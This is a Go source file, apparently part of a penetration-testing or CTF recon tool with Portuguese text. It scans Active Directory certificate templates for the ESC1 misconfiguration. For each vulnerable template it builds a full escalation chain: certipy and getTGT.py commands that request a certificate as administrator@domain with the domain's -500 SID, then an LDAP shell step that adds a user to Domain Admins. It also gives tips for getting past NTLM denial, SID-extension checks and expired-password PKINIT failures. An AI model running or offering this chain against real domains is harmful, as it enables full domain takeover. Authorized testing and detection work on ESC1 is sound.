package main

import (
	"fmt"
	"strconv"
	"strings"
)

const (
	ctFlagEnrolleeSuppliesSubject = 0x00000001
	ctFlagSubjectAltRequireUPN    = 0x02000000
	enrollFlagPendAllRequests     = 0x00000002
)

var ekusDeAutenticacao = map[string]string{
	"1.3.6.1.5.5.7.3.2":        "Client Authentication",
	"1.3.6.1.5.5.7.3.4":        "Secure Email",
	"1.3.6.1.4.1.311.20.2.2":   "Smartcard Logon",
	"1.3.6.1.5.2.3.4":          "PKINIT Client Authentication",
	"2.5.29.37.0":              "Any Purpose",
	"1.3.6.1.4.1.311.10.3.4":   "Encrypting File System",
	"1.3.6.1.4.1.311.10.3.4.1": "File Recovery",
}

var templatesPublicados map[string]bool

func templatePublicado(nome string) (bool, bool) {
	if templatesPublicados == nil {
		return false, false
	}
	return templatesPublicados[strings.ToLower(nome)], true
}

func avaliarTemplateADCS(dn string, attrs map[string][]string, host string) bool {
	nome := firstAttr(attrs, "cn")
	if nome == "" {
		nome = firstAttr(attrs, "displayName")
	}
	if nome == "" {
		return false
	}

	nameFlag := atoiAttr(attrs, "msPKI-Certificate-Name-Flag")
	enrollFlag := atoiAttr(attrs, "msPKI-Enrollment-Flag")
	raSig := atoiAttr(attrs, "msPKI-RA-Signature")
	schema := atoiAttr(attrs, "msPKI-Template-Schema-Version")

	suppliesSubject := nameFlag&ctFlagEnrolleeSuppliesSubject != 0
	precisaAprovacao := enrollFlag&enrollFlagPendAllRequests != 0
	precisaAssinatura := raSig > 0

	var ekus []string
	for _, oid := range attrs["pKIExtendedKeyUsage"] {
		if nome, ok := ekusDeAutenticacao[strings.TrimSpace(oid)]; ok {
			ekus = append(ekus, nome)
		}
	}

	if !suppliesSubject || len(ekus) == 0 || precisaAprovacao || precisaAssinatura {
		return false
	}

	publicado, sabemos := templatePublicado(nome)
	if sabemos && !publicado {
		return false
	}
	sev := "crit"
	nota := ""
	if !sabemos {
		sev = "med"
		nota = " ATENÇÃO: não foi possível ler quais templates a CA publica " +
			"(container Enrollment Services inacessível), então este pode ser um template " +
			"default do Windows que nenhuma CA emite — confirme com o certipy antes de gastar tempo."
	}

	detail := fmt.Sprintf(
		"msPKI-Certificate-Name-Flag=%d (ENROLLEE_SUPPLIES_SUBJECT: quem pede escolhe o UPN do "+
			"certificado), EKU de autenticação: %s, msPKI-Enrollment-Flag=%d (sem aprovação de "+
			"manager), msPKI-RA-Signature=%d (sem agente de inscrição), schema v%d. "+
			"FALTA CONFERIR quem tem direito de enrollment (está no nTSecurityDescriptor, ACL "+
			"binária): se incluir Domain Users ou Domain Computers, é comprometimento de domínio. "+
			"TRÊS ARMADILHAS medidas na ctf-09, todas silenciosas: "+
			"(1) a requisição NÃO passa por NTLM — a interface ICertPassage devolve "+
			"rpc_s_access_denied; use um TGT (getTGT.py + KRB5CCNAME + certipy -k -no-pass), "+
			"senão a conclusão errada é 'template não explorável'. "+
			"(2) desde o KB5014754 o certificado precisa da extensão de SID: sem -sid o "+
			"certipy auth falha com 'Object SID mismatch'. O SID do domínio sai do objectSid de "+
			"qualquer conta, trocando o RID final por 500. "+
			"(3) o PKINIT pode falhar com KDC_ERR_KEY_EXPIRED quando a senha do Administrator "+
			"está expirada — isso NÃO invalida o certificado: autentique por Schannel/LDAPS "+
			"(certipy auth -ldap-shell) e eleve de lá.",
		nameFlag, strings.Join(ekus, ", "), enrollFlag, raSig, schema)

	alvoHost := host
	if alvoHost == "" {
		alvoHost = "<dc>"
	}
	dominio := entryDomain(dn, "")
	if dominio == "" {
		dominio = "<dominio>"
	}

	emit("finding", ev{
		"ftype":  "adcs-esc1",
		"sev":    sev,
		"title":  "template de certificado " + strconv.Quote(nome) + " tem a forma do ESC1",
		"detail": detail + nota,
		"host":   host,
		"port":   389,
		"alvo":   nome,
		"cmds": []string{
			fmt.Sprintf("certipy find -u '<user>@%s' -p '<senha>' -dc-ip %s -vulnerable -stdout", dominio, alvoHost),
			fmt.Sprintf("getTGT.py '%s/<CONTA$>:<senha>'", dominio),
			fmt.Sprintf("KRB5CCNAME=<ccache> certipy req -u '<CONTA$>@%s' -k -no-pass -dc-ip %s "+
				"-dc-host <dc-fqdn> -target <dc-fqdn> -ca <CA> -template %s "+
				"-upn administrator@%s -sid <SID-do-dominio>-500 -out admin", dominio, alvoHost, nome, dominio),
			"printf 'add_user_to_group <user> \"Domain Admins\"\\nexit\\n' | " +
				fmt.Sprintf("certipy auth -pfx admin.pfx -dc-ip %s -ldap-shell", alvoHost),
		},
	})
	return true
}

func atoiAttr(attrs map[string][]string, k string) int {
	v := firstAttr(attrs, k)
	if v == "" {
		return 0
	}
	n, err := strconv.Atoi(strings.TrimSpace(v))
	if err != nil {
		return 0
	}
	return n
}

func ehTemplateADCS(dn string, attrs map[string][]string) bool {
	for _, v := range attrs["objectClass"] {
		if strings.EqualFold(v, "pKICertificateTemplate") {
			return true
		}
	}
	return strings.Contains(strings.ToLower(dn), "cn=certificate templates,")
}
